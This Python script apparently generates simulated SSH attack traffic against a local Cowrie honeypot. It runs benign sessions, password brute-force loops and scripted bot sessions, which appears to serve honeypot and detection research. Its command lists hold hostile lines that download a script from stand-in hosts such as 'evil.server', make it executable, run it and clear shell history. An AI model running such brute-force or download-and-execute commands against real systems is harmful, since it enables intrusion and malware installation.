
import paramiko
import random
import time
import logging
import warnings

# Suppress cryptography warnings that sometimes appear
warnings.filterwarnings(action='ignore', module='.*paramiko.*')

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

COWRIE_HOST = "127.0.0.1"
COWRIE_PORT = 2222

possible_commands = ["ls -la", "whoami", "id", "pwd", "wget http://bad.com/file.sh", "chmod +x file.sh", "./file.sh", "history -c"]

def run_ssh_session(username, password, commands, sleep_duration=0, is_bruteforce=False):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        # Increase timeout slightly and disable banner timeout issues
        client.connect(COWRIE_HOST, port=COWRIE_PORT, username=username, password=password, timeout=10, auth_timeout=10, banner_timeout=10)
        
        if is_bruteforce:
            logger.info(f"Bruteforce unexpectedly succeeded for {username}:{password}")
        
        chan = client.invoke_shell()
        for cmd in commands:
            chan.send(cmd + "\n")
            time.sleep(0.5) # small delay simulating human/bot typing speed
            
        time.sleep(sleep_duration) # stay connected
        chan.close()
    except paramiko.AuthenticationException:
        if not is_bruteforce:
            logger.warning(f"Auth failed for {username}:{password} during a normal phase.")
        # Brute force expects to fail, so we don't log every single fail to keep console clean
    except Exception as e:
        # Avoid logging socket close errors aggressively
        pass
    finally:
        client.close()

def simulate_real_attacks():
    logger.info("STARTING AUTOMATED SSH TCP ATTACKS AGAINST COWRIE...")
    logger.info(f"Targeting honeypot at {COWRIE_HOST}:{COWRIE_PORT}")
    
    # 1. 25 Benign Sessions
    logger.info("Initializing phase 1: Generating 25 Benign Sessions...")
    for i in range(25):
        cmds = ["uname -a"] * random.randint(0, 3)
        duration = random.uniform(2.0, 5.0)  # Downscaled duration slightly to run smoothly
        run_ssh_session("root", "password", cmds, sleep_duration=duration)
        if (i+1) % 5 == 0:
            logger.info(f" -> {i+1}/25 benign sessions completed.")

    # 2. 3 Brute Force Attacks
    logger.info("Initializing phase 2: Generating 3 Brute Force Attacks...")
    for b in range(3):
        bf_attempts = random.randint(15, 60)
        logger.info(f" -> Brute force attacker {b+1}/3 firing {bf_attempts} login attempts...")
        for i in range(bf_attempts):
            run_ssh_session("admin", f"pass{i}", [], is_bruteforce=True)

    # 3. 3 Bot/Heavy Exploitation Attacks
    logger.info("Initializing phase 3: Generating 3 Bot/Heavy Exploitation Attacks...")
    for i in range(3):
        cmds = []
        last_cmd = None
        for _ in range(random.randint(40, 90)):
            cmd = random.choice(possible_commands)
            while cmd == last_cmd: cmd = random.choice(possible_commands)
            cmds.append(cmd)
            last_cmd = cmd
            
        duration = random.uniform(5.0, 10.0)
        run_ssh_session("user", "user", cmds, sleep_duration=duration)
        logger.info(f" -> Bot Attack {i+1}/3 completed.")

    # 4. 2 Stealth Attacks
    logger.info("Initializing phase 4: Generating 2 Stealth Phase Attacks...")
    for i in range(2):
        cmds = ["wget http://evil.server/malware.sh -O /tmp/script.sh"]
        duration = random.uniform(1.0, 3.0)
        run_ssh_session("root", "password", cmds, sleep_duration=duration)
        logger.info(f" -> Stealth Attack {i+1}/2 completed.")

    logger.info("SUCCESS: All 33 real TCP attacker profiles have finished successfully!")

if __name__ == "__main__":
    simulate_real_attacks()
